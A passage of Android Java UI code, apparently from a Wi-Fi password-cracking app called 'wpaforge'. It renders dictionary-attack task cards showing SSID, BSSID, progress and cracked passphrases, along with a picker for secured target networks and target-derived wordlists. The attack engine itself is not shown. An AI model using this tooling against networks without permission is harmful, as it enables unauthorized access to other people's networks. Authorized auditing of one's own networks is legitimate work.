        if (mainScroll == null || y <= 0) return;
        mainScroll.post(() -> {
            if (mainScroll.getChildCount() == 0) return;
            int contentH = mainScroll.getChildAt(0).getHeight();
            int viewH = mainScroll.getHeight();
            int max = Math.max(0, contentH - viewH);
            mainScroll.scrollTo(0, Math.min(y, max));
        });
    }

    /** 队列汇总条（只在多任务时出现） */
    private View summaryBar() {
        int running = 0, paused = 0, pending = 0, done = 0;
        for (TaskQueue.Task t : queueCache) {
            switch (t.state) {
                case RUNNING: running++; break;
                case PAUSED: paused++; break;
                case PENDING: pending++; break;
                default: done++; break;
            }
        }
        StringBuilder sb = new StringBuilder();
        if (running > 0) sb.append("● ").append(running).append("   ");
        if (paused > 0) sb.append("‖ ").append(paused).append("   ");
        if (pending > 0) sb.append("○ ").append(pending).append("   ");
        if (done > 0) sb.append("✓ ").append(done);

        TextView t = new TextView(this);
        t.setText(sb.toString().trim());
        t.setTextSize(AmberTheme.FS_BODY);
        t.setTextColor(running > 0 ? OK_GREEN : (paused > 0 ? AMBER : TEXT_DIM));
        t.setBackground(roundBgStroked(AmberTheme.CARD_2, AmberTheme.EDGE, AmberTheme.RADIUS_CHIP, 0.8f));
        t.setPadding(px(14), px(10), px(14), px(10));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = px(8);
        t.setLayoutParams(lp);
        return t;
    }

    /** 文件名里不允许出现的字符（SSID 可能带这些） */
    private static final String FNAME_BAD = "[\\\\/:*?\"<>|]";
    private static final int AMBER = AmberTheme.ACCENT;
    private static final int PAUSE_BG = AmberTheme.WARN_BG;

    /** 单个任务卡片 */
    private View taskCard(TaskQueue.Task task) {
        // 1.9.68 质感重做：不再用整块纯色底（真机上像三块深灰砖头），
        // 改成「统一卡面色 + 一条 3dp 状态色条 + 极低对比描边」：
        //   · 卡面色统一 → 列表成组，不像三种不同材质拼起来
        //   · 左侧色条承载状态（命中绿 / 暂停琥珀 / 进行中琥珀 / 停止红灰）
        //   · 描边让卡片边界立得住（近黑底上同色矩形本来分不开）
        int accentBar = task.state == TaskQueue.State.DONE_HIT ? OK_GREEN
                : task.state == TaskQueue.State.PAUSED ? AMBER
                : task.state == TaskQueue.State.RUNNING ? AMBER
                : task.state == TaskQueue.State.STOPPED ? DANGER
                : AmberTheme.TEXT_FAINT;

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setBackground(io.github.wlmosv_png.wpaforge.ui.UiKit.glassRoundStroked(
                dp(AmberTheme.RADIUS_CARD), dp(0.8f)));
        LinearLayout.LayoutParams rowLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rowLp.bottomMargin = px(10);
        row.setLayoutParams(rowLp);

        // 左侧状态色条（圆角，与卡片同高）
        View barLeft = new View(this);
        barLeft.setBackground(roundBg(accentBar, 2f));
        LinearLayout.LayoutParams blp0 = new LinearLayout.LayoutParams(px(3),
                ViewGroup.LayoutParams.MATCH_PARENT);
        blp0.setMargins(px(10), px(14), px(0), px(14));
        row.addView(barLeft, blp0);

        LinearLayout item = new LinearLayout(this);
        item.setOrientation(LinearLayout.VERTICAL);
        item.setBackground(null);
        item.setPadding(px(14), px(15), px(16), px(15));
        row.addView(item, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = px(9);
        item.setLayoutParams(lp);

        // 第一行：SSID + 状态徽章
        LinearLayout head = new LinearLayout(this);
        head.setOrientation(LinearLayout.HORIZONTAL);
        head.setGravity(Gravity.CENTER_VERTICAL);

        TextView title = new TextView(this);
        title.setText(task.ssid);
        title.setTextSize(AmberTheme.FS_STATE);
        title.setTextColor(TEXT);
        title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        title.setSingleLine(true);
        title.setEllipsize(TextUtils.TruncateAt.END);
        head.addView(title, new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        TextView badge = new TextView(this);
        badge.setText(badgeText(task.state));
        badge.setTextSize(AmberTheme.FS_SMALL);
        badge.setTextColor(badgeFgFor(task));
        badge.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        badge.setBackground(roundBg(badgeBgFor(task), AmberTheme.RADIUS_CHIP));
        badge.setPadding(px(10), px(4), px(10), px(4));
        head.addView(badge);

        item.addView(head);

        // 第二行：BSSID 与信号
        TextView sub = new TextView(this);
        sub.setText(task.bssid + "   " + task.rssi + "dBm");
        sub.setTextSize(AmberTheme.FS_LABEL);
        sub.setTextColor(TEXT_DIM);
        sub.setPadding(0, px(5), 0, 0);
        item.addView(sub);

        // 第三行：字典 + 进度
        TextView meta = new TextView(this);
        String hit = task.hitPassword == null || task.hitPassword.isEmpty()
                ? "" : L.f("\n口令: %s", "\nPassphrase: %s", task.hitPassword);
        String modeTag = L.s("Root", "Root");
        // 1.9.68：进度用 completedCount（续跑边界 + 本轮已试），
        // 与「本轮试了 N 条」自洽 —— 不再出现「进度 0 / 3336」却「本轮试了 22 条」。
        meta.setText(L.f("%s 模式 · 字典 %s（%s）\n已试 %d / %d%s%s%s",
                "%s mode · dictionary %s (%s)\nTried %d / %d%s%s%s",
                modeTag,
                task.dictName,
                io.github.wlmosv_png.wpaforge.audit.DictRule.formatCount(task.dictSize),
                task.completedCount(), task.dictSize,
                task.testedThisRun > 0
                    ? L.f("   · 本次累计 %d 条 · 已排除 %d 条",
                            "   · %d so far · %d ruled out",
                            task.testedThisRun,
                            Math.max(0, task.excluded > 0 ? task.excluded
                                    : io.github.wlmosv_png.wpaforge.CrackService.lastExcludedCount())) : "",
                hit,
                missCaveat(task)));
        meta.setTextSize(AmberTheme.FS_SMALL);
        meta.setTextColor(TaskQueue.State.DONE_HIT == task.state ? OK_GREEN : TEXT_DIM);
        meta.setLineSpacing(px(4), 1f);
        meta.setPadding(0, px(8), 0, 0);
        item.addView(meta);

        // 进度条（细线）
        if (task.dictSize > 0) {
            // 1.9.68：进度条改为**自绘**（TrackBar）。原来用 LayerDrawable +
            // 「widthPixels * p - px(64)」猜宽度，p=0 时算出负数、p 稍大就溢满，
            // 真机表现为「0 / 3336 却满格」。自绘按实际测量宽度画，0 就是 0。
            TrackBar bar = new TrackBar(this);
            bar.set(task.displayProgress(),
                    task.state == TaskQueue.State.DONE_HIT ? OK_GREEN
                            : task.state == TaskQueue.State.PAUSED ? AMBER : ACCENT);
            LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, px(4));
            blp.topMargin = px(12);
            item.addView(bar, blp);
        }

        // 暂停时给一句明确提示
        if (task.state == TaskQueue.State.PAUSED) {
            TextView tip = new TextView(this);
            tip.setText(L.f("已暂停在 %d / %d，点「继续」从这里接着跑",
                    "Paused at %d / %d — tap Resume to continue from here",
                    task.completedCount(), task.dictSize));
            tip.setTextSize(AmberTheme.FS_SMALL);
            tip.setTextColor(AMBER);
            tip.setPadding(0, px(10), 0, 0);
            item.addView(tip);
        }

        // 操作行
        LinearLayout ops = new LinearLayout(this);
        ops.setOrientation(LinearLayout.HORIZONTAL);
        ops.setPadding(0, px(12), 0, 0);

        switch (task.state) {
            case PAUSED:
                ops.addView(smallChip(L.s("▶ 继续", "▶ Resume"), OK_GREEN, v -> resumeTask(task)));
                break;
            case RUNNING:
                ops.addView(smallChip(L.s("‖ 暂停", "‖ Pause"), AMBER, v -> {
                    if (crackService != null) crackService.pause();
                    appendStreamColored(L.s("正在暂停…（进度会保留）", "Pausing… (progress kept)"), ACCENT);
                }));
                break;
            case PENDING:
                ops.addView(smallChip(L.s("▶ 开始", "▶ Start"), OK_GREEN, v ->
                        CrackService.start(MainActivity.this)));
                break;
            default:
                break;
        }
        ops.addView(smallChip(L.s("移除", "Remove"), DANGER, v -> {
            TaskQueue.remove(this, task.id);
            refreshQueue();
        }));
        item.addView(ops);

        return row;
    }

    private android.graphics.drawable.Drawable trackDrawable() {
        android.graphics.drawable.GradientDrawable g =
                new android.graphics.drawable.GradientDrawable();
        g.setColor(AmberTheme.NEUTRAL_BG);
        g.setCornerRadius(px(2));
        return g;
    }

    /** 已经跑过的那一段 */
    /**
     * 任务卡里的细进度条（1.9.68 自绘）。
     *
     * <p>为什么不用 LayerDrawable：它的前景层没有可靠的「按父宽裁切」语义，
     * 之前只能靠猜像素宽度，p=0 会算出负数、p 稍大就满格 ——
     * 这就是「进度 0 / 3336 但条是满的」的根因。
     * 自绘按 {@code getWidth()} 精确裁剪，比例永远等于数值。
     */
    private static final class TrackBar extends View {
        private final Paint bgPaint = new Paint(Paint.ANTI_ALIAS_FLAG);
        private final Paint fgPaint = new Paint(Paint.ANTI_ALIAS_FLAG);
        private final RectF rect = new RectF();
        private float ratio;

        TrackBar(Context c) {
            super(c);
            bgPaint.setColor(AmberTheme.CARD_3);
        }

        void set(float ratio, int color) {
            this.ratio = Math.max(0f, Math.min(1f, ratio));
            fgPaint.setColor(color);
            invalidate();
        }

        @Override protected void onDraw(Canvas cv) {
            float h = getHeight();
            float r = h / 2f;
            rect.set(0, 0, getWidth(), h);
            cv.drawRoundRect(rect, r, r, bgPaint);
            if (ratio > 0f) {
                rect.set(0, 0, Math.max(h, getWidth() * ratio), h);
                cv.drawRoundRect(rect, r, r, fgPaint);
            }
        }
    }

    /**
     * 进度条的**前景**（1.9.68 重做）。
     *
     * <p>旧实现用 {@code widthPixels * p - px(64)} 猜宽度：屏幕宽与卡片内宽不是一回事，
     * 再减去 64px 后，p=0 时会得到负数、p 稍大就溢满整条 ——
     * 真机上就出现「进度 0 / 3336」但进度条却是满格。
     *
     * <p>现在改用 {@link android.graphics.drawable.ClipDrawable} 包裹渐变前景：
     * 宽度由父层决定，只裁切比例，0 就是 0。
     */
    private android.graphics.drawable.Drawable progressDrawable(TaskQueue.Task task) {
        int c1 = task.state == TaskQueue.State.DONE_HIT ? OK_GREEN
                : task.state == TaskQueue.State.PAUSED ? AMBER : ACCENT;
        android.graphics.drawable.GradientDrawable g =
                new android.graphics.drawable.GradientDrawable(
                        android.graphics.drawable.GradientDrawable.Orientation.LEFT_RIGHT,
                        new int[]{c1, c1});
        g.setCornerRadius(px(3));
        int level = Math.round(task.displayProgress() * 10000f);
        android.graphics.drawable.ClipDrawable clip =
                new android.graphics.drawable.ClipDrawable(g, Gravity.START,
                        android.graphics.drawable.ClipDrawable.HORIZONTAL);
        clip.setLevel(Math.max(0, Math.min(10000, level)));
        return clip;
    }

    /**
     * 刷新「计划 / 本次跳过」那一行。
     *
     * <p>数据来自 {@code CrackService} 的只读静态快照（条数 + 一行摘要），
     * 不含候选、口令或任何内部标识。两项都为空时整行隐藏 ——
     * 单字典、无历史时不该多出一行噪音。
     */
    private void refreshPlanLine() {
        String plan = CrackService.planSummary();
        int sc = CrackService.lastSkippedConfirmed();
        int su = CrackService.lastSkippedUndetermined();

        // 第一层：计划与跳过（planLineView）
        // 1.9.69：**不再同时打印 summary 与结构化两行** —— 用户截图里「计划第 2/2 本…」
        // 与「第 2/2 本 · 当前…」是同一件事说了两遍，信息密度翻倍还互相打架。
        // 计划模式下只保留下面那段结构化文案；非计划模式才用 summary。
        StringBuilder pb = new StringBuilder();
        // 1.9.69：单字典模式**一律不显示计划行**。
        // 旧实现只在非计划模式 append summary，但服务端残留的 LAST_PLAN_SUMMARY
        // 仍会被读到，于是单字典运行中冒出「计划第 2/2 本 · 已命中」（真机截图）。
        if (!usePlanMode && plan != null && !plan.isEmpty()) pb.append(plan);
        if (!usePlanMode) {
            pb.setLength(0);   // 单字典：清掉任何计划残留
        }
        if (sc + su > 0) {
            if (pb.length() > 0) pb.append("\n");
            pb.append(L.s("跳过 " + (sc + su) + " 条（此前已试过 " + sc
                            + " · 未确定 " + su + "）",
                    "skipped " + (sc + su) + " (" + sc + " tried before · " + su + " undetermined)"));
        }
        // 计划模式：第几本 / 当前 / 下一本 / 整体进度（单独一行，不与其他信息混排）
        // 1.9.69：**必须** usePlanMode 为真才渲染 —— 单字典模式下绝不显示计划信息。
        if (usePlanMode && livePlan() != null) {
            CrackService svc = liveService();
            io.github.wlmosv_png.wpaforge.audit.DictPlan live =
                    svc == null ? null : svc.planForDisplay();
            if (live != null && !live.items.isEmpty() && !live.state.isTerminal()) {
                /* 1.9.87：整体进度改为**结构化口径** —— 完成 / 跳过 / 失败 / 剩余
                 * 分别计数，整体百分比只按「已得出结论的本数」算，
                 * 当前本自己的进度单独展示。不再用一个浮点数冒充全部信息。 */
                io.github.wlmosv_png.wpaforge.audit.DictPlan.Progress pg = live.snapshot();
                if (pb.length() > 0) pb.append("\n");
                pb.append(L.s(pg.labelZh(), pg.labelEn()));
                if (pg.currentPercent > 0) {
                    pb.append(L.s("　（本本 " + pg.currentPercent + "%）",
                            " (this one " + pg.currentPercent + "%)"));
                }
            }
        }
        if (planLineView != null) {
            planLineView.setText(pb.toString());
            planLineView.setVisibility(pb.length() == 0 ? View.GONE : View.VISIBLE);
        }

        // 第二层：运行参数（目标 / 模式 / 过滤 / 待执行）—— 独立视图
        if (runMetaView != null) {
            /* 这一行说的是「**实际在跑什么**」，所以用 runningMode()（1.9.114）。
             *
             * 演变过程：
             *   裸 usePlanMode   → 计划终结后仍写「计划」（1.9.112 修）
             *   planModeActive() → 用户选择与队列仍可能不一致（1.9.114 再修）
             * 后者在真机上表现为：队列里一条 PAUSED 单字典任务、prefs 却记着
             * 启用过计划 → 字典行说「单字典」、这一行说「计划」，同屏两个跑法。
             *
             * 现在与字典行、计划行共用同一个判据，三处不可能再各说各话。 */
            String mode = RUN_PLAN.equals(runningMode())
                    ? L.s("计划", "Plan") : L.s("单字典", "Single");
            String pol = CrackService.lastSkipPolicyId() == 1
                    ? L.s("省时", "save-time") : L.s("保守", "conservative");
            int work = CrackService.lastWorkTotal();
            // 1.9.68：目标单独一行，模式/过滤/待执行**另起一行靠右**，
            // 不再把四段全塞进一行导致换行后堆成一坨。
            // 1.9.68：参数块**整体靠右**（setGravity(END)），
            // 与左上角的「目标」形成左右分列；不再把四段挤在同一行。
            StringBuilder mb = new StringBuilder();
            mb.append(mode);
            mb.append(L.s(" · 过滤 ", " · filter ")).append(pol);
            if (work > 0) {
                /* 1.9.100：跑起来之后「待执行 N」名不副实（N 是本次工作量，
                 * 其中一些已经跑过）。改成中性的「共 N 条」。 */
                mb.append(L.s(" · 共 ", " · ")).append(work).append(L.s(" 条", ""));
            }
            boolean show = work > 0 || !currentTargetKey().isEmpty();
            runMetaView.setText(mb.toString());
            runMetaView.setVisibility(show ? View.VISIBLE : View.GONE);
        }
    }

    /**
     * 未命中徽章：有「无结论」条目时换成警示色。
     *
     * <p>语义缺口（2026-10-24 最终审计发现）：一次全部无结论的结束也被写成「未命中」，
     * 读起来像"已证实密码不在字典里"。那种结束**没有证据**证明密码错，所以给警示色，
     * 并在卡片正文里注明无结论条数。
     */
    private int badgeBgFor(TaskQueue.Task task) {
        if (task != null && task.state == TaskQueue.State.DONE_MISS
                && task.missInconclusive > 0) {
            return AmberTheme.WARN_BG;
        }
        return badgeBg(task.state);
    }

    private int badgeFgFor(TaskQueue.Task task) {
        if (task != null && task.state == TaskQueue.State.DONE_MISS
                && task.missInconclusive > 0) {
            return ACCENT;
        }
        return badgeFg(task.state);
    }

    /** 未命中且有未证实条目时，卡片正文里那行说明（空串＝不拼这一行）。 */
    private String missCaveat(TaskQueue.Task task) {
        if (task == null || task.state != TaskQueue.State.DONE_MISS
                || task.missInconclusive <= 0) {
            return "";
        }
        // 1.9.69：旧文案把正常未命中写成「无结论…建议核对环境后重跑」——
        // 用户会读成「软件出问题了」。改成中性陈述：试过了、没中，就这一句。
        return L.f("\n未命中 · 这 %d 条这次没拿到明确答复，会自动再试",
                "\nno match · %d got no clear answer; will retry",
                task.missInconclusive);
    }

    private String badgeText(TaskQueue.State st) {
        switch (st) {
            case RUNNING:   return L.s("进行中", "Running");
            case PAUSED:    return L.s("已暂停", "Paused");
            case PENDING:   return L.s("待处理", "Pending");
            case DONE_HIT:  return L.s("已破解", "Cracked");
            case DONE_MISS: return L.s("未命中", "No match");
            case STOPPED:   return L.s("已停止", "Stopped");
            default: return "?";
        }
    }

    private int badgeFg(TaskQueue.State st) {
        switch (st) {
            case RUNNING:   return AmberTheme.ON_ACCENT;
            case PAUSED:    return AmberTheme.ON_ACCENT;
            case DONE_HIT:  return AmberTheme.ON_ACCENT;
            case PENDING:   return TEXT_DIM;
            default: return TEXT_DIM;
        }
    }

    private int badgeBg(TaskQueue.State st) {
        switch (st) {
            case RUNNING:   return OK_GREEN;
            case PAUSED:    return AMBER;
            case DONE_HIT:  return OK_GREEN;
            case PENDING:   return AmberTheme.NEUTRAL_BG;
            case DONE_MISS: return AmberTheme.NEUTRAL_BG;
            case STOPPED:   return AmberTheme.DANGER_BG;
            default: return AmberTheme.NEUTRAL_BG;
        }
    }

    private Button smallChip(String label, int color, View.OnClickListener l) {
        Button b = new Button(this);
        b.setText(label);
        b.setAllCaps(false);
        b.setTextSize(AmberTheme.FS_SMALL);
        b.setTextColor(color);
        b.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        b.setBackground(roundBg(AmberTheme.CARD_3, AmberTheme.RADIUS_CHIP));
        b.setMinWidth(0); b.setMinimumWidth(0);
        b.setMinHeight(0); b.setMinimumHeight(0);
        b.setStateListAnimator(null);
        b.setPadding(px(14), px(7), px(14), px(7));
        b.setOnClickListener(l);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.rightMargin = px(7);
        b.setLayoutParams(lp);
        return b;
    }

    private void refreshQueue() {
        ui.post(() -> {
            queueCache.clear();
            queueCache.addAll(TaskQueue.load(this));
            renderQueue();
            renderProgressCardState();   // 队列是权威：一更新就重画状态行（见下方说明）
            // 队列是持久化权威：刚读到盘就顺手把「目标/字典」的显示对齐一次
            // （界面被系统重建、服务已不在时，就靠这一步把两张卡补回来）
            restoreSelectionFromAuthority();
            /* **权威一变就必须重画状态行。**
             * 踩过的坑：onTaskDone 里先 renderProgressCardState() 再 refreshQueue()
             * ——渲染那刻 queueCache 还是旧的 RUNNING，而这里更新完缓存却没重画。
             * 结果任务早已 DONE_MISS，状态行却永远停在「运行中 100%」；
             * 用户点「先算了」之后那张卡还挂着"运行中"，像程序没结束。 */
        });
    }

    /** 队列里第一个进行中/待处理的任务 */
    private TaskQueue.Task currentTaskFromQueue() {
        for (TaskQueue.Task t : queueCache) {
            if (t.state == TaskQueue.State.RUNNING) return t;
        }
        for (TaskQueue.Task t : queueCache) {
            if (t.state == TaskQueue.State.PENDING) return t;
        }
        return null;
    }

    /** 继续一个暂停的任务 */
    private void resumeTask(TaskQueue.Task task) {
        task.state = TaskQueue.State.PENDING;
        TaskQueue.update(this, task);
        /* 1.9.99：继续的是这条任务 → 顶部必须显示它的目标（BOUND）。
         * 否则「显示 A、继续跑 B」这种分裂会一直在。 */
        try {
            final io.github.wlmosv_png.wpaforge.core.NetRecord tn = task.toNetRecord();
            if (tn != null && tn.ssid != null && !tn.ssid.isEmpty()) {
                targetNet = tn;
                targetState = io.github.wlmosv_png.wpaforge.audit.TargetState.bindTask(this, tn);
                updateTargetLabel();
                refreshSkippedForCurrentDict();
            }
        } catch (Throwable ignored) {}
        CrackService.start(this);
        refreshQueue();
    }

    /**
     * 网络信息卡的两层。
     *
     * <p>第一层：网络名 + 安全类型胶囊；第二层：信号 · 信道 · 频段。
     * 改版前这两类信息拼在同一个字符串里 —— 长 SSID 会把 dBm/信道/安全类型挤掉，
     * 而且「哪个是名字、哪个是状态」要靠读才知道。
     *
     * <p>数据来源与改版前**完全相同**（{@code targetNet} 的既有字段），
     * 只是分别写进两个 View。
     */
    /**
     * 字典面板 / 线索面板显示「本目标」的唯一来源（2026-12-05，P0-D1）。
     *
     * <p>与破解页的 {@link #updateTargetLabel()} 读**同一个** {@link #targetState}。
     * 以前这里读 {@code Prefs.targetLabel}，破解页读 {@code targetNet}，
     * 两个源必然漂移 —— 真机实测出现过「未选择目标」与「本目标: B210」同屏。
     *
     * <p>返回空串表示「没有目标」；调用方据此显示「未选择网络」。
     */
    private String targetDisplayForPanel() {
        final io.github.wlmosv_png.wpaforge.audit.TargetState ts = targetState;
        if (ts == null || ts.validity
                == io.github.wlmosv_png.wpaforge.audit.TargetState.Validity.NONE) {
            return "";
        }
        /* 面板前面已经写了「本目标: 」，这里只给名字部分。
         * 不能直接返回 displayName() —— REMEMBERED 时它会带「上次: 」前缀，
         * 拼出来是「本目标: 上次: B210」，读着别扭。 */
        if (ts.validity
                == io.github.wlmosv_png.wpaforge.audit.TargetState.Validity.REMEMBERED) {
            return ts.label.isEmpty()
                    ? L.s("上次的目标（未确认）", "last target (unconfirmed)")
                    : L.s(ts.label + "（上次用过，未确认）",
                            ts.label + " (last used, unconfirmed)");
        }
        return ts.displayName();
    }

    private void updateTargetLabel() {
        if (connectTargetView == null) return;
        /* 读 targetState，不读 targetNet（2026-12-05，P0-D1 根治）。
         *
         * 三种语义必须分开显示，不能一律「未选择目标」：
         *   NONE       → 未选择
         *   REMEMBERED → 上次: X（未确认）   ← 历史，不是当前有效目标
         *   SELECTED/BOUND → 真实显示名
         *
         * 以前这里只看 targetNet（进程重启后恒 null），
         * 于是「上次用过 B210」被显示成「未选择目标」，
         * 而字典面板读 Prefs 显示 B210 —— 同屏两个答案。 */
        final io.github.wlmosv_png.wpaforge.audit.TargetState ts = targetState;
        if (ts == null || ts.validity == io.github.wlmosv_png.wpaforge.audit
                .TargetState.Validity.NONE) {
            connectTargetView.setText(L.s("未选择目标 —— 点这里选择",
                    "No target — tap to select"));
            connectTargetView.setTextColor(TEXT_DIM);
            if (netSecChip != null) netSecChip.setVisibility(View.GONE);
            if (netBssidView != null) netBssidView.setVisibility(View.GONE);
            if (netMetaView != null) {
                netMetaView.setText(L.s("信号 · 信道 · 频段", "signal · channel · band"));
            }
        } else if (ts.net == null) {
            /* REMEMBERED 但拿不到完整 NetRecord（老版本只存了 key+label）。
             * 只能显示「上次是 X（未确认）」，**不能**当目标用 ——
             * 所以安全类型胶囊隐藏、信号行留空提示。 */
            connectTargetView.setText(ts.displayName());
            connectTargetView.setTextColor(TEXT_DIM);
            if (netSecChip != null) netSecChip.setVisibility(View.GONE);
            if (netBssidView != null) netBssidView.setVisibility(View.GONE);
            if (netMetaView != null) {
                netMetaView.setText(L.s("点这里重新选择目标",
                        "Tap to pick the target again"));
            }
        } else {
            final NetRecord tn = ts.net;
            connectTargetView.setText(ts.validity == io.github.wlmosv_png.wpaforge.audit
                    .TargetState.Validity.REMEMBERED
                    ? ts.displayName() : tn.displayName());
            connectTargetView.setTextColor(
                    ts.validity == io.github.wlmosv_png.wpaforge.audit
                            .TargetState.Validity.REMEMBERED ? TEXT_DIM : TEXT);
            /* 1.9.99：REMEMBERED（上次记忆，未确认）不得冒充当前目标。
             *
             * 旧实现在这一支里无论 REMEMBERED 还是 SELECTED 都把安全类型胶囊
             * 和信号行照常显示 —— 于是「上次: X（未确认）」旁边挂着 WPA2 和
             * 「-36 dBm · ch5」，读起来就像这个网络此刻正在跑。
             * 真机 1.9.98 截图就是这个形态，而实际在跑的是另一个网络。
             *
             * 现在：未确认时隐藏胶囊，信号行明确标注「上次记录」。
             */
            final boolean remembered = ts.validity
                    == io.github.wlmosv_png.wpaforge.audit.TargetState.Validity.REMEMBERED;
            if (netSecChip != null) {
                if (remembered) {
                    netSecChip.setVisibility(View.GONE);
                } else {
                    netSecChip.setText(securityLabel(tn.security));
                    netSecChip.setVisibility(View.VISIBLE);
                }
            }
            if (netMetaView != null) {
                netMetaView.setText(tn.rssi + " dBm"
                        + "   ·   ch" + tn.channel
                        + "   ·   " + (tn.is5Ghz ? "5 GHz" : "2.4 GHz")
                        + (remembered
                            ? L.s("   ·   上次记录，未确认", "   ·   last seen, unconfirmed")
                            : ""));
            }
            if (netBssidView != null) {
                /* BSSID 单独一行 —— 两个 AP 同叫「2.4G-3」时，这一行是唯一能区分它们的。
                 * 未确认（REMEMBERED）时同样显示，但前缀说明它是上次记录的。 */
                final String b = tn.bssid == null ? "" : tn.bssid;
                if (b.isEmpty()) {
                    netBssidView.setVisibility(View.GONE);
                } else {
                    netBssidView.setText(remembered
                            ? L.s("AP " + b + "（上次记录）", "AP " + b + " (last seen)")
                            : L.s("AP " + b, "AP " + b));
                    netBssidView.setVisibility(View.VISIBLE);
                }
            }
        }
        updateEmptyHint();
    }

    private void showTargetPicker() {
        if (lastRecords.isEmpty()) {
            Toast.makeText(this, L.s("还没有扫描结果，请先去观测页", "No scan results yet. Go to the Observe tab first."), Toast.LENGTH_SHORT).show();
            return;
        }
        List<String> labels = new ArrayList<>();
        final List<NetRecord> selectable = new ArrayList<>();
        for (NetRecord r : lastRecords) {
            if (r.security == NetRecord.Security.OPEN) continue;
            /* 1.9.100：标签必须带 BSSID。
             * 现场两台 AP 同名「2.4G-3」，旧标签只差 dBm，用户根本选不准 ——
             * 而两者的已试记录、计划、进度全是**分开**的。 */
            labels.add(r.displayName() + "   " + r.bssid + "   (" + r.rssi + "dBm)");
            selectable.add(r);
        }
        if (selectable.isEmpty()) {
            Toast.makeText(this, L.s("扫描结果里没有加密网络", "No secured networks in the scan results"), Toast.LENGTH_SHORT).show();
            return;
        }
        // 系统 AlertDialog（层级永远正确，不出现「点了没反应」）
        final NetRecord[] arr = selectable.toArray(new NetRecord[0]);
        // 用自研 NetDialog（暗色圆角），跟 App 其它弹窗统一。
        // 这里原来是系统 AlertDialog，白底 Material 风格，很跳。
        io.github.wlmosv_png.wpaforge.ui.NetDialog td =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.f("选择目标（%d 个加密网络）", "Select target (%d secured)",
                                selectable.size()), null);
        for (int i = 0; i < arr.length; i++) {
            final int idx = i;
            td.addItem(labels.get(i), dd -> {
                onTargetPicked(arr[idx]);
            });
        }
        td.setNegative(L.s("取消", "Cancel"), null);
        td.show();
    }

    /**
     * 用户点选了一个目标（1.9.99 统一入口）。
     *
     * <p>必须做三件事，缺一件就会出真机事故：
     * <ol>
     *   <li>标记 {@link #userPickedTargetThisSession} —— 否则队列里别的目标的
     *       暂停任务会在下一次 restore 时把用户刚选的目标顶掉；</li>
     *   <li>重新判定「本目标还有没有多字典计划」—— 计划是按目标键隔离的，
     *       从有计划的 A 切到没计划的 B 时若仍留在计划模式，
     *       点「开始」会弹「计划为空」，用户会以为按钮坏了；</li>
     *   <li>刷新两张卡与跳过计数。</li>
     * </ol>
     */
    private void onTargetPicked(io.github.wlmosv_png.wpaforge.core.NetRecord net) {
        if (net == null) return;
        final String oldKey = targetState == null ? "" : targetState.key;
        final String newKey = io.github.wlmosv_png.wpaforge.audit.TriedSet
                .targetKey(net.bssid, net.ssid);
        targetNet = net;
        targetState = io.github.wlmosv_png.wpaforge.audit.TargetState.select(this, net);
        userPickedTargetThisSession = true;
        revalidatePlanForCurrentTarget();
        /* 1.9.99：**派生字典是绑在目标上的**。
         *
         * 「按目标派生」用的是 SSID / BSSID / 厂商标识，换目标后那份候选列表
         * 与新目标毫无关系；继续拿它开跑等于用 A 家的词表去试 B 家。
         * 旧实现换目标后什么都不做 —— 界面显示新目标、字典仍是旧目标的派生结果。
         *
         * 这里只清「派生」这一类（画像/文件/通用生成器与目标无关，保留不动），
         * 并明确告诉用户为什么被清。
         */
        if (!oldKey.isEmpty() && !oldKey.equals(newKey)
                && SRC_PROFILE.equals(currentDictSource)) {
            dictLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.INFO,
                    L.s("切换目标", "target changed"),
                    L.s("原「按目标派生」的字典绑的是上一个目标，已清空；请按新目标重新派生。",
                            "The target-derived dictionary belonged to the previous target "
                                    + "and was cleared; derive again for the new target."),
                    null);
            // 走唯一写入口（同步工作台 + 快照 + 两张卡），不手写 currentDict 字段
            applyDict(java.util.Collections.<Candidate>emptyList(), "", "", "");
        }
        refreshAllTargetDependentUi();
    }

    /**
     * **所有随目标变化的显示，一处列全、一处调用**（1.9.115）。
     *
     * <h3>为什么要收敛成一个方法</h3>
     * 换目标原本是手写一串刷新，实测（2026-12-20 虚拟屏）漏了整整四项：
     * <pre>
     *   切到一条任务都没有的网络后：
     *     顶部目标      → 新网络 ✓
     *     字典行/状态行  → 新网络 ✓
     *     进度卡大字     → 仍写「已暂停」        ✗ 没重画
     *     百分比         → 仍是「0.36%」         ✗ 没重画
     *     已试/总数      → 仍是「7 / 1,944」      ✗ 模型没清
     *     计划行/按钮    → 仍是上一个目标的状态    ✗ 没重画
     * </pre>
     * 这就是「换目标后整个页面在展示别的网络」的真相：不是某一处算错，
     * 而是<b>刷新清单散落在调用方</b>，谁加新显示就多一个漏点。
     *
     * <p>现在：凡是与目标有关的显示都必须在下面出现一次，
     * 任何「换了目标」的路径只调这一个方法。加新显示时改这里，
     * 不必再去每一条调用路径上补。
     */
    private void refreshAllTargetDependentUi() {
        updateTargetLabel();
        updateConnectDict();
        updateDictStatus();
        refreshSkippedForCurrentDict();
        refreshPlanLine();
        updateConnectMode();
        /* 进度卡：先让模型按新目标重新对齐（见 syncProgressModel），再统一渲染。
         * 顺序不能反 —— renderProgressCardState 内部会 seed 一次，
         * 但模型里如果还留着旧目标的任务 id，seed 会因为 id 相同而跳过。 */
